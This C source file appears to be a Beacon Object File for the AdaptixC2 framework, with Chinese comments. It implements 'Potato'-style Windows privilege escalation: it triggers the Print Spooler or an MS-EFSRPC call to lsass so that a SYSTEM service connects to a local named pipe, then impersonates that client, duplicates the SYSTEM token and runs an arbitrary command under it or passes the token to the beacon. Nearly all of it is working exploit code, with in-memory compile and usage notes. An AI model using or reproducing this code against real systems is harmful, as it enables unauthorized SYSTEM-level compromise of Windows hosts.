// ============================================================================
//  potato_tail.c — 土豆家族（GodPotato/SweetPotato/JuicyPotato/PrintSpoofer…）
//  的「公共尾段」BOF 化骨架，用于 AdaptixC2 beacon 的 `execute bof`（纯内存）
// ============================================================================
//  为什么要这么拆：
//    所有土豆变体的差别只有「触发端」(trigger) —— 让某个高权限服务去连你的
//    命名管道。触发之后的部分是同一个：ImpersonateNamedPipeClient →
//    DuplicateTokenEx(SecurityImpersonation→TokenPrimary) →
//    CreateProcessWithTokenW / BeaconUseToken。
//    所以维护 1 份尾段 + N 个 trigger 函数，而不是 N 个 exe。
//
//  参数（由 axs 用 ax.bof_pack 打包，与 Extension-Kit 的 DCOMPotato 同格式）：
//    int    mode     0=自检(同用户)  1=spooler 触发  2=只做尾段(由外部触发)
//    wstr   cmd      触发成功后要执行的命令行（mode=0 时可空）
//
//  编译（产出 COFF，不是 PE，目标机零落地）：
//    x86_64-w64-mingw32-gcc -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-ident -o potato_tail.x64.o potato_tail.c
//    i686-w64-mingw32-gcc   -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-ident -o potato_tail.x86.o potato_tail.c
//
//  用法（axs）：execute bof "<...>/potato_tail.x64.o" <bof_pack 结果>
// ============================================================================

#include <windows.h>
#include <winspool.h>

// ---- 最小 beacon.h（符号名由 COFF 加载器按 __imp_ 前缀 + djb2 哈希解析）----
typedef struct {
    char* original;
    char* buffer;
    int   size;
    int   length;
} datap;

DECLSPEC_IMPORT void  BeaconDataParse(datap* parser, char* buffer, int size);
DECLSPEC_IMPORT int   BeaconDataInt(datap* parser);
DECLSPEC_IMPORT char* BeaconDataExtract(datap* parser, int* size);
DECLSPEC_IMPORT void  BeaconPrintf(int type, const char* fmt, ...);
DECLSPEC_IMPORT BOOL  BeaconIsAdmin();
DECLSPEC_IMPORT BOOL  BeaconUseToken(HANDLE token);

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

// ---- 动态解析的 Win32（BOF 惯例：DLL$Func，加载器用 LoadLibraryA + 哈希找符号）----
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateNamedPipeA(LPCSTR, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, LPSECURITY_ATTRIBUTES);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ConnectNamedPipe(HANDLE, LPOVERLAPPED);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateEventA(LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCSTR);
/* 这两个在现代 Windows 的 kernel32 里没有按名导出（只在 kernelbase 里），
   主仓库 bof_loader 已加跨模块兜底（kernelbase/kernel32/advapi32/ntdll），
   所以这里照 CS BOF 的习惯写 KERNEL32$ 就行。 */
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ImpersonateNamedPipeClient(HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$RevertToSelf(void);

DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ReadFile(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateThread(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetCurrentProcessId(void);
DECLSPEC_IMPORT void   WINAPI KERNEL32$Sleep(DWORD);
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR);
DECLSPEC_IMPORT FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);

DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$OpenProcessToken(HANDLE, DWORD, PHANDLE);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$DuplicateTokenEx(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$GetTokenInformation(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$LookupPrivilegeValueA(LPCSTR, LPCSTR, PLUID);

DECLSPEC_IMPORT BOOL   WINAPI ADVAPI32$CreateProcessWithTokenW(HANDLE, DWORD, LPCWSTR, LPWSTR, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);

// spooler 触发（PrintSpoofer 路线）：让 spoolsv 主动连我们的管道
/* winspool.drv 模块名带扩展名，无法写成 C 标识符：运行时用 LoadLibraryA + GetProcAddress 解析 */

// ---------------------------------------------------------------------------
//  尾段：拿到 impersonation token 之后提权
// ---------------------------------------------------------------------------
static HANDLE g_pipe = INVALID_HANDLE_VALUE;
static char   g_pipeName[MAX_PATH];
static wchar_t g_pipeNameW[MAX_PATH];

static BOOL BuildPipeName(void)
{
    DWORD pid = KERNEL32$GetCurrentProcessId();
    const char* hex = "0123456789abcdef";
    const char* pre = "\\\\.\\pipe\\";
    char* out = g_pipeName;
    unsigned int v[2];
    v[0] = pid;
    v[1] = (unsigned int)(ULONG_PTR)&g_pipe;

    while (*pre) *out++ = *pre++;
    for (int n = 0; n < 2; n++) {
        for (int s = 28; s >= 0; s -= 4)
            *out++ = hex[(v[n] >> s) & 0xF];
    }
    *out = 0;
    // 宽字符版本（spooler 触发必须是 UNICODE 路径）
    int i = 0;
    for (; g_pipeName[i] && i < MAX_PATH - 1; i++)
        g_pipeNameW[i] = (wchar_t)g_pipeName[i];
    g_pipeNameW[i] = 0;
    return TRUE;
}

// ---- 最小 DCE/RPC 客户端（mode 2：MS-EFSRPC，EfsPotato / SharpEfsPotato 路线）----
// 不走 rpcrt4 的 RPC 运行时（BOF 里加载 rpcrt4 会带来一串 CRT 依赖），
// 直接在命名管道上按 DCE/RPC 5.0 手写 bind + request 两个 PDU。
// 接口：efsrpc  c681d488-d850-11d0-8c52-00c04fd90f7e v1.0
// 方法：opnum 0 = EfsRpcOpenFileRaw(handle, FileName, Flags)
// 语义：lsass 以 SYSTEM 身份解析 FileName → 主动连 \\127.0.0.1\pipe\<我们的管道>
//       → 我们 ImpersonateNamedPipeClient 就拿到 SYSTEM 令牌。
static void Put16(BYTE* p, unsigned short v) { p[0] = (BYTE)v; p[1] = (BYTE)(v >> 8); }
static void Put32(BYTE* p, unsigned int v)
{ p[0] = (BYTE)v; p[1] = (BYTE)(v >> 8); p[2] = (BYTE)(v >> 16); p[3] = (BYTE)(v >> 24); }

static void RpcHdr(BYTE* b, BYTE ptype, unsigned int fragLen, unsigned int callId)
{
    b[0] = 5; b[1] = 0; b[2] = ptype; b[3] = 0x03;   /* ver, minor, ptype, FIRST|LAST frag */
    b[4] = 0x10; b[5] = 0; b[6] = 0; b[7] = 0;       /* drep: little-endian, ASCII, IEEE */
    Put16(b + 8, (unsigned short)fragLen);
    Put16(b + 10, 0);                                 /* auth_len */
    Put32(b + 12, callId);
}

/* 接口/方法（MS-EFSR 3.1.4.2）：
     \pipe\lsarpc -> 接口 c681d488-d850-11d0-8c52-00c04fd90f7e v1.0
     \pipe\efsrpc -> 接口 df1941c5-fe89-4e79-bf10-463657acf44d v1.0   ← 两条管道的 IID 不同
     opnum 0 = EfsRpcOpenFileRaw, 1 = EfsRpcReadFileRaw, 2 = EfsRpcWriteFileRaw,
     3 = EfsRpcCloseRaw, 4 = EfsRpcEncryptFileSrv, 5 = EfsRpcDecryptFileSrv
   实测（Win10 22631，2026-12-15）：
     - bind 必须带 p_cont_list_t 的 reserved2（2 字节），否则 BIND_NACK(13)
     - bind 成功但接口/服务未注册 → 请求回 FAULT(3) 0x1c010003 = NCA_S_UNK_IF
     - opnum 1 不是 EncryptFileSrv（早期版本写错了），正确是 4 */
static BOOL TriggerEfs(void)
{
    static const BYTE kIidLsa[16] = {   /* c681d488-d850-11d0-8c52-00c04fd90f7e */
        0x88,0xD4,0x81,0xC6, 0x50,0xD8, 0xD0,0x11, 0x8C,0x52,0x00,0xC0,0x4F,0xD9,0x0F,0x7E };
    static const BYTE kIidPipe[16] = {  /* df1941c5-fe89-4e79-bf10-463657acf44d */
        0xC5,0x41,0x19,0xDF, 0x89,0xFE, 0x79,0x4E, 0xBF,0x10,0x46,0x36,0x57,0xAC,0xF4,0x4D };
    static const BYTE kNdr[16] = {
        0x04,0x5D,0x88,0x8A, 0xEB,0x1C, 0xC9,0x11, 0x9F,0xE8,0x00,0xC0,0x4F,0xD9,0x12,0x2F };
    static const char* kPipes[2] = { "\\\\.\\pipe\\lsarpc", "\\\\.\\pipe\\efsrpc" };

    /* 目标：\\127.0.0.1\pipe\<我们的管道名>（g_pipeName 形如 \\.\pipe\<hex>） */
    char unc[260];
    {
        const char* p = g_pipeName;
        if (p[0] == '\\' && p[1] == '\\' && p[2] == '.' && p[3] == '\\' && p[4] == 'p')
            p += 9;                       /* 跳过 \\.\pipe */
        else
            p = g_pipeName;
        const char* pre = "\\\\127.0.0.1\\pipe\\";
        int i = 0;
        while (pre[i]) { unc[i] = pre[i]; i++; }
        int j = 0;
        while (p[j] && i < (int)sizeof(unc) - 2) { unc[i++] = p[j++]; }
        unc[i] = 0;
    }
    int uncChars = 0;
    while (unc[uncChars]) uncChars++;

    int sent = 0;

    for (int pi = 0; pi < 2; pi++) {
        const BYTE* iid = (pi == 0) ? kIidLsa : kIidPipe;

        /* 3 种尝试（每次重新连接+绑定，因为 FAULT 后关联可能已断）：
             0) opnum 0 + [out] hContext 的指针 referent（MS-EFSR IDL 第一个参数）
             1) opnum 0 不带该 referent
             2) opnum 4 = EfsRpcEncryptFileSrv（仅 FileName） */
        for (int attempt = 0; attempt < 3; attempt++) {
            unsigned short opnum = (attempt == 2) ? 4 : 0;
            HANDLE h = KERNEL32$CreateFileA(kPipes[pi], GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                            OPEN_EXISTING, 0, NULL);
            if (h == INVALID_HANDLE_VALUE) {
                BeaconPrintf(CALLBACK_OUTPUT, "efs: open %s failed (%lu)\n", kPipes[pi], KERNEL32$GetLastError());
                break;                                  /* 管道打不开：换下一条 */
            }
            DWORD wrote = 0, read = 0;
            BYTE resp[1024];

            /* ---- BIND ---- */
            BYTE bind[128];
            int i = 16;
            Put16(bind + i, 4280); i += 2;              /* max_xmit_frag */
            Put16(bind + i, 4280); i += 2;              /* max_recv_frag */
            Put32(bind + i, 0);    i += 4;              /* assoc_group */
            bind[i++] = 1; bind[i++] = 0;               /* n_ctx_items, reserved */
            Put16(bind + i, 0);    i += 2;              /* reserved2（p_cont_list_t） */
            Put16(bind + i, 0);    i += 2;              /* p_cont_id */
            bind[i++] = 1; bind[i++] = 0;               /* n_transfer_syn, reserved */
            for (int k = 0; k < 16; k++) bind[i++] = iid[k];
            Put16(bind + i, 1); i += 2; Put16(bind + i, 0); i += 2;   /* if_ver 1.0 */
            for (int k = 0; k < 16; k++) bind[i++] = kNdr[k];
            Put16(bind + i, 2); i += 2; Put16(bind + i, 0); i += 2;   /* NDR 2.0 */
            RpcHdr(bind, 11 /*BIND*/, (unsigned int)i, 1);

            if (!KERNEL32$WriteFile(h, bind, (DWORD)i, &wrote, NULL) || wrote != (DWORD)i) {
                BeaconPrintf(CALLBACK_OUTPUT, "efs: %s bind write failed (%lu)\n", kPipes[pi], KERNEL32$GetLastError());
                KERNEL32$CloseHandle(h);
                break;
            }
            if (!KERNEL32$ReadFile(h, resp, sizeof(resp), &read, NULL) || read < 16) {
                BeaconPrintf(CALLBACK_OUTPUT, "efs: %s bind read failed (%lu)\n", kPipes[pi], KERNEL32$GetLastError());
                KERNEL32$CloseHandle(h);
                break;
            }
            if (resp[2] != 12) {
                BeaconPrintf(CALLBACK_OUTPUT, "efs: %s bind rejected (ptype=%u len=%lu) hex:",
                             kPipes[pi], (unsigned)resp[2], read);
                ULONG dn = read < 24 ? read : 24;
                for (ULONG k = 0; k < dn; k++)
                    BeaconPrintf(CALLBACK_OUTPUT, " %02x", (unsigned)resp[k]);
                BeaconPrintf(CALLBACK_OUTPUT, "\n");
                KERNEL32$CloseHandle(h);
                break;                                  /* 连接/协商失败：这条管道不用再试 */
            }

            /* BIND_ACK 的 per-context 结果：0=接受，非 0=接口或传输语法被拒 */
            {
                ULONG off = 24;                          /* 16 hdr + 2+2+4 */
                if (read >= 26) {
                    ULONG secLen = (ULONG)resp[24] | ((ULONG)resp[25] << 8);
                    off = 26 + secLen;
                    off = (off + 3) & ~3UL;              /* sec_addr 后 4 字节对齐 */
                }
                if (off + 8 <= read) {
                    unsigned char  nres   = resp[off];
                    unsigned short result = (unsigned short)(resp[off + 4] | (resp[off + 5] << 8));
                    unsigned short reason = (unsigned short)(resp[off + 6] | (resp[off + 7] << 8));
                    BeaconPrintf(CALLBACK_OUTPUT, "efs: %s bind ack n_results=%u result=%u reason=%u\n",
                                 kPipes[pi], (unsigned)nres, (unsigned)result, (unsigned)reason);
                    if (nres > 0 && result != 0) {
                        BeaconPrintf(CALLBACK_OUTPUT, "efs: %s interface rejected by server\n", kPipes[pi]);
                        KERNEL32$CloseHandle(h);
                        break;
                    }
                }
            }

            /* ---- REQUEST ---- */
            BYTE req[600];
            int q = 16;
            int stubStart = 24;                          /* 16 hdr + alloc_hint(4) + ctx(2) + opnum(2) */
            int s = stubStart;
            if (attempt == 0) { Put32(req + s, 0x00020000); s += 4; }   /* [out] hContext 指针 referent */
            Put32(req + s, 0x00020000); s += 4;          /* FileName 指针 referent */
            Put32(req + s, (unsigned int)(uncChars + 1)); s += 4;   /* max_count（含结尾 0） */
            Put32(req + s, 0); s += 4;                              /* offset */
            Put32(req + s, (unsigned int)uncChars); s += 4;         /* actual_count */
            for (int k = 0; k < uncChars; k++) { req[s++] = (BYTE)unc[k]; req[s++] = 0; }
            req[s++] = 0; req[s++] = 0;                  /* 结尾 NUL */
            while ((s - stubStart) & 3) req[s++] = 0;    /* 4 字节对齐 */
            if (opnum == 0) { Put32(req + s, 1); s += 4; }   /* Flags = CREATE_FOR_IMPORT */

            int stubLen = s - stubStart;
            Put32(req + q, (unsigned int)stubLen); q += 4; /* alloc_hint */
            Put16(req + q, 0); q += 2;                     /* p_cont_id */
            Put16(req + q, opnum); q += 2;
            RpcHdr(req, 0 /*REQUEST*/, (unsigned int)s, (unsigned int)(2 + attempt));

            if (!KERNEL32$WriteFile(h, req, (DWORD)s, &wrote, NULL) || wrote != (DWORD)s) {
                BeaconPrintf(CALLBACK_OUTPUT, "efs: %s opnum=%u write failed (%lu)\n",
                             kPipes[pi], (unsigned)opnum, KERNEL32$GetLastError());
                KERNEL32$CloseHandle(h);
                continue;
            }
            sent = 1;

            unsigned int status = 0;
            DWORD r = 0;
            if (KERNEL32$ReadFile(h, resp, sizeof(resp), &r, NULL) && r >= 24) {
                unsigned ptype = (unsigned)resp[2];
                if (ptype == 2 /*RESPONSE*/ && r >= 28) {
                    /* 返回码在 RESPONSE PDU 的**最后 4 字节**（stub 之后） */
                    status = (unsigned int)resp[r - 4] | ((unsigned int)resp[r - 3] << 8)
                           | ((unsigned int)resp[r - 2] << 16) | ((unsigned int)resp[r - 1] << 24);
                } else if (ptype == 3 /*FAULT*/ && r >= 28) {
                    /* FAULT 的 fault_code 在 body 起始（offset 24） */
                    status = (unsigned int)resp[24] | ((unsigned int)resp[25] << 8)
                           | ((unsigned int)resp[26] << 16) | ((unsigned int)resp[27] << 24);
                }
                BeaconPrintf(CALLBACK_OUTPUT, "efs: %s opnum=%u attempt=%d ptype=%u status=0x%08x\n",
                             kPipes[pi], (unsigned)opnum, attempt, ptype, status);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "efs: %s opnum=%u attempt=%d sent (no response parse)\n",
                             kPipes[pi], (unsigned)opnum, attempt);
            }
            KERNEL32$CloseHandle(h);

            if (status == 0)
                return TRUE;                         /* 调用成功：已发出，等连接 */
        }
    }

    /* 注意：即使返回码非 0（例如 ERROR_ACCESS_DENIED），服务端在解析 UNC 路径时也可能
       已经连上我们的管道 —— 所以只要发出去过请求就返回 TRUE，由超时等待来判定结果。 */
    if (sent) {
        BeaconPrintf(CALLBACK_OUTPUT, "efs: request sent (non-zero status; waiting for callback anyway)\n");
        return TRUE;
    }
    BeaconPrintf(CALLBACK_ERROR, "efs: no RPC call could be sent (lsarpc / efsrpc)\n");
    return FALSE;
}

// 触发端：把高权限连接送到管道上。返回 TRUE 表示已有人连上来。
static BOOL TriggerSeImpersonate(int mode)
{
    if (mode == 0) {
        // 自检：本进程用当前身份连一次，只为验证 尾段 逻辑跑得通
        // 注意：CreateFile 不指定 SQOS 时默认是 SecurityAnonymous，服务端
        // ImpersonateNamedPipeClient 会拿 ERROR_CANNOT_IMPERSONATE (1368)。
        // 自检必须带上 SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION（实测踩过）。
        HANDLE h = KERNEL32$CreateFileA(g_pipeName, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                        OPEN_EXISTING,
                                        SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION, NULL);
        if (h == INVALID_HANDLE_VALUE) {
            BeaconPrintf(CALLBACK_ERROR, "selftest: client connect failed (%lu)\n", KERNEL32$GetLastError());
            return FALSE;
        }
        DWORD w = 0;
        KERNEL32$WriteFile(h, "x", 1, &w, NULL);
        KERNEL32$CloseHandle(h);
        return TRUE;
    }

    if (mode == 1) {
        // PrintSpoofer 路线：spoolsv 会以 SYSTEM 连回来（要求 Spooler 服务在跑）
        HMODULE hSpool = KERNEL32$LoadLibraryA("winspool.drv");
        if (!hSpool) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: winspool.drv load failed\n");
            return FALSE;
        }
        typedef BOOL (WINAPI *pOpenPrinterA)(LPSTR, LPHANDLE, LPPRINTER_DEFAULTSA);
        typedef DWORD (WINAPI *pRpcRemote)(HANDLE, DWORD, DWORD, LPWSTR, DWORD, LPWSTR);
        pOpenPrinterA pOpen = (pOpenPrinterA)KERNEL32$GetProcAddress(hSpool, "OpenPrinterA");
        pRpcRemote   pRpc  = (pRpcRemote)KERNEL32$GetProcAddress(hSpool, "RpcRemoteFindFirstPrinterChangeNotificationEx");
        if (!pOpen || !pRpc) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: exports not found\n");
            return FALSE;
        }
        HANDLE hPrinter = NULL;
        if (!pOpen("\\\\127.0.0.1", &hPrinter, NULL) || hPrinter == NULL) {
            BeaconPrintf(CALLBACK_ERROR, "spooler: OpenPrinter failed, service down? (%lu)\n", KERNEL32$GetLastError());
            return FALSE;
        }
        pRpc(hPrinter, 0 /*PRINTER_CHANGE_ADD_JOB*/, 0, g_pipeNameW, 0, NULL);
        KERNEL32$CloseHandle(hPrinter);
        return TRUE;   // 是否真的连上来，由 ConnectNamedPipe 的结果决定
    }

    if (mode == 2) {
        // EFS-RPC 触发（EfsPotato / SharpEfsPotato 路线）：lsass 以 SYSTEM 身份解析
        // \\127.0.0.1\pipe\<管道> → 主动连上我们的管道。
        return TriggerEfs();
    }

    if (mode == 4) {
        // 保留给后续变体（DCOM / RpcSs / WinRM）：同一接口，换 trigger 函数即可。
        BeaconPrintf(CALLBACK_ERROR,
                     "mode 4: DCOM/RpcSs/WinRM trigger not ported yet (see bof/triggers/README.md)\n");
        return FALSE;
    }

    if (mode == 3) {
        // 外部触发：管道已建好，直接等对端连入。
        // 用法：先跑本 BOF（异步 -a），再用另一个 trigger BOF / 进程去连 g_pipeName。
        BeaconPrintf(CALLBACK_OUTPUT, "mode 3: waiting for external trigger on %s\n", g_pipeName);
        return TRUE;
    }

    BeaconPrintf(CALLBACK_ERROR, "unknown mode %d\n", mode);
    return FALSE;
}

static DWORD WINAPI SelfTestThread(LPVOID param)
{
    KERNEL32$Sleep(150);
    /* mode 0 走的就是这个线程（go() 里 CreateThread(SelfTestThread)），不是
       TriggerSeImpersonate(0)；两处都得带 SQOS，否则 CreateFile 默认
       SecurityAnonymous → 服务端 ImpersonateNamedPipeClient 拿 1368。 */
    HANDLE h = KERNEL32$CreateFileA(g_pipeName, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                                    OPEN_EXISTING,
                                    SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        DWORD w = 0;
        KERNEL32$WriteFile(h, "x", 1, &w, NULL);
        /* 等对端（服务端）模拟完并关闭，再断开；立刻 Close 会让
           ImpersonateNamedPipeClient 拿不到有效客户端信息 */
        KERNEL32$Sleep(500);
        KERNEL32$CloseHandle(h);
    }
    return 0;
}

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);

    int   mode = BeaconDataInt(&parser);
    int   cmdLen = 0;
    char* cmdW = BeaconDataExtract(&parser, &cmdLen);   // UTF-16 命令行
    wchar_t* cmd = (wchar_t*)cmdW;

    BeaconPrintf(CALLBACK_OUTPUT, "potato_tail: mode=%d admin=%d build=%s\n", mode, BeaconIsAdmin(), "efs-iid-fix");

    BuildPipeName();
    BeaconPrintf(CALLBACK_OUTPUT, "pipe: %s\n", g_pipeName);

    g_pipe = KERNEL32$CreateNamedPipeA(
        g_pipeName,
        PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
        PIPE_TYPE_BYTE | PIPE_WAIT | PIPE_REJECT_REMOTE_CLIENTS,
        1, 0x1000, 0x1000, 0, NULL);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "CreateNamedPipeA failed (%lu)\n", KERNEL32$GetLastError());
        return;
    }

    HANDLE hSelfThread = NULL;
    if (mode == 0)
        hSelfThread = KERNEL32$CreateThread(NULL, 0, SelfTestThread, NULL, 0, NULL);
    else if (!TriggerSeImpersonate(mode)) {
        BeaconPrintf(CALLBACK_ERROR, "trigger failed\n");
        KERNEL32$CloseHandle(g_pipe);
        return;
    }

    /* 等触发端连上来 —— 必须有超时：
       ConnectNamedPipe 是阻塞的，触发没成功（比如 EFS-RPC 被补丁拒了）就会永远卡在
       这里，BOF 的输出要等 go() 返回才回传 → 客户端表现为"打完没回显、任务卡住"。
       改成 overlapped + WaitForSingleObject(WAIT_TIMEOUT) 后一定会返回并打印诊断。 */
    HANDLE hEv = KERNEL32$CreateEventA(NULL, TRUE, FALSE, NULL);
    OVERLAPPED ov;
    {
        BYTE* pv = (BYTE*)&ov;
        for (unsigned k = 0; k < sizeof(OVERLAPPED); k++) pv[k] = 0;
    }
    ov.hEvent = hEv;
    BOOL connOk = KERNEL32$ConnectNamedPipe(g_pipe, &ov);
    DWORD connErr = connOk ? 0 : KERNEL32$GetLastError();
    if (!connOk && connErr == ERROR_IO_PENDING) {
        DWORD wr = KERNEL32$WaitForSingleObject(hEv, 6000);
        if (wr == WAIT_TIMEOUT) {
            BeaconPrintf(CALLBACK_ERROR,
                         "no trigger connection within 6s (trigger sent but nobody connected)\n");
            KERNEL32$CloseHandle(g_pipe);
            if (hEv) KERNEL32$CloseHandle(hEv);
            return;
        }
        if (wr != WAIT_OBJECT_0) {
            BeaconPrintf(CALLBACK_ERROR, "wait for pipe connect failed (wait=%lu)\n", wr);
            KERNEL32$CloseHandle(g_pipe);
            if (hEv) KERNEL32$CloseHandle(hEv);
            return;
        }
    } else if (!connOk && connErr != ERROR_PIPE_CONNECTED && connErr != ERROR_NO_DATA) {
        BeaconPrintf(CALLBACK_ERROR, "ConnectNamedPipe failed (%lu)\n", connErr);
        KERNEL32$CloseHandle(g_pipe);
        if (hEv) KERNEL32$CloseHandle(hEv);
        return;
    }
    if (hEv) KERNEL32$CloseHandle(hEv);

    if (!KERNEL32$ImpersonateNamedPipeClient(g_pipe)) {
        BeaconPrintf(CALLBACK_ERROR, "ImpersonateNamedPipeClient failed (%lu)\n", KERNEL32$GetLastError());
        KERNEL32$CloseHandle(g_pipe);
        return;
    }

    // 当前线程现在带着 pipe 客户端的身份（理想情况下是 SYSTEM）
    HANDLE hImp = NULL, hPrim = NULL;
    BOOL ok = FALSE;

    if (ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(), TOKEN_DUPLICATE | TOKEN_QUERY, &hImp)) {
        if (ADVAPI32$DuplicateTokenEx(hImp, MAXIMUM_ALLOWED, NULL,
                                      SecurityImpersonation, TokenPrimary, &hPrim)) {
            if (cmd && cmd[0]) {
                STARTUPINFOW si = { 0 };
                PROCESS_INFORMATION pi = { 0 };
                si.cb = sizeof(si);
                ok = ADVAPI32$CreateProcessWithTokenW(hPrim, 0 /*LOGON_WITH_PROFILE*/,
                                                      NULL, cmd, 0, NULL, NULL, &si, &pi);
                if (ok) {
                    BeaconPrintf(CALLBACK_OUTPUT, "spawned pid=%lu under impersonated token\n", pi.dwProcessId);
                    KERNEL32$CloseHandle(pi.hProcess);
                    KERNEL32$CloseHandle(pi.hThread);
                } else {
                    BeaconPrintf(CALLBACK_ERROR, "CreateProcessWithTokenW failed (%lu)\n", KERNEL32$GetLastError());
                }
            } else {
                // 不落地执行：直接把 SYSTEM 令牌塞给 beacon 会话
                ok = BeaconUseToken(hPrim);
                if (mode == 0)
                    BeaconPrintf(ok ? CALLBACK_OUTPUT : CALLBACK_ERROR,
                                 "BeaconUseToken -> %s\n",
                                 ok ? "SELF (mode 0 selftest: own token, NOT SYSTEM)" : "failed");
                else
                    BeaconPrintf(ok ? CALLBACK_OUTPUT : CALLBACK_ERROR,
                                 "BeaconUseToken -> %s\n",
                                 ok ? "SYSTEM (check whoami / priv)" : "failed");
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "DuplicateTokenEx failed (%lu)\n", KERNEL32$GetLastError());
        }
    } else {
        BeaconPrintf(CALLBACK_ERROR, "OpenProcessToken failed (%lu)\n", KERNEL32$GetLastError());
    }

    KERNEL32$RevertToSelf();
    if (hImp)  KERNEL32$CloseHandle(hImp);
    if (hPrim) KERNEL32$CloseHandle(hPrim);
    KERNEL32$CloseHandle(g_pipe);
}
